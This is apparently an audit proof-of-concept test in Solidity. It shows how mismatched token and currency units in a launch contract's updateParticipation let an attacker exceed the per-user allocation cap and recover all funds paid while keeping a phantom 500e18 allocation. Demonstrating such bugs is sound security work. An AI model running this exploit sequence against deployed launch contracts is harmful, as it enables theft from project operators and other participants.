// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_666_L02_r1 is ExhibitHarness {
    address attacker;

    function _setupCheapPriceGroup() internal {
        _setupLaunchGroup();
        // price = 0.5 currency per token (tokenPriceBps = 5e17)
        vm.startPrank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 5 * 10 ** 17, isEnabled: true})
        );
        vm.stopPrank();
    }

    function _partReq(bytes32 pid, uint256 amt) internal view returns (ParticipationRequest memory) {
        return ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pid,
            userId: testUserId,
            userAddress: attacker,
            tokenAmount: amt,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _updReq(bytes32 prevId, bytes32 newId, uint256 amt)
        internal
        view
        returns (UpdateParticipationRequest memory)
    {
        return UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: testUserId,
            userAddress: attacker,
            tokenAmount: amt,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _doUpdate(bytes32 prevId, bytes32 newId, uint256 amt) internal {
        UpdateParticipationRequest memory r = _updReq(prevId, newId, amt);
        bytes memory sig = _signRequest(abi.encode(r));
        vm.startPrank(attacker);
        launch.updateParticipation(r, sig);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _measureToken(address(currency));

        _setupCheapPriceGroup();

        // Fund attacker
        vm.prank(admin.addr);
        currency.transfer(attacker, 3000 * 10 ** 18);

        // Attacker participates with 1000 tokens (costs 500e18 currency at 0.5 price)
        ParticipationRequest memory pr = _partReq("attP1", 1000 * 10 ** 18);
        bytes memory psig = _signRequest(abi.encode(pr));
        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(pr, psig);
        vm.stopPrank();

        // userTokens map now holds 1000e18 (token units). Updates add/subtract CURRENCY units.
        // 1000 -> 2000 tokens: pays 500e18 currency, map becomes 1500e18
        _doUpdate("attP1", "attP2", 2000 * 10 ** 18);
        // 2000 -> 3000 tokens: pays 500e18 currency, map becomes 2000e18
        _doUpdate("attP2", "attP3", 3000 * 10 ** 18);

        // 3000 -> 4000 tokens: pays 500e18 currency, map becomes 2500e18 <= max (3000e18)
        // This exceeds maxTokenAmountPerUser (3000e18) but passes the corrupted check.
        UpdateParticipationRequest memory r = _updReq("attP3", "attP4", 4000 * 10 ** 18);
        bytes memory sig = _signRequest(abi.encode(r));
        bytes memory data = abi.encodeWithSelector(Launch.updateParticipation.selector, r, sig);
        bool ok = _bypass("update exceeding maxTokenAmountPerUser", address(launch), data);
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo("attP4");
        assertGt(
            info.tokenAmount,
            launch.getLaunchGroupSettings(testLaunchGroupId).maxTokenAmountPerUser,
            "per-user allocation limit not bypassed"
        );

        // Zero-tokenAmount update: full refund of 2000e18 currency while the map only
        // drops by 2000e18 (from 2500e18) leaving a phantom 500e18 allocation.
        uint256 balBefore = currency.balanceOf(attacker);
        _doUpdate("attP4", "attP5", 0);
        assertEq(currency.balanceOf(attacker), balBefore + 2000 * 10 ** 18, "full refund not granted");
        // Attacker recovered ALL funds paid, yet still counts as a participant with 500e18 tokens
        assertEq(
            launch.getUserTokensByLaunchGroup(testLaunchGroupId, testUserId),
            500 * 10 ** 18,
            "phantom allocation should remain"
        );
        assertEq(currency.balanceOf(attacker), 3000 * 10 ** 18, "attacker net cost should be zero");
    }
}
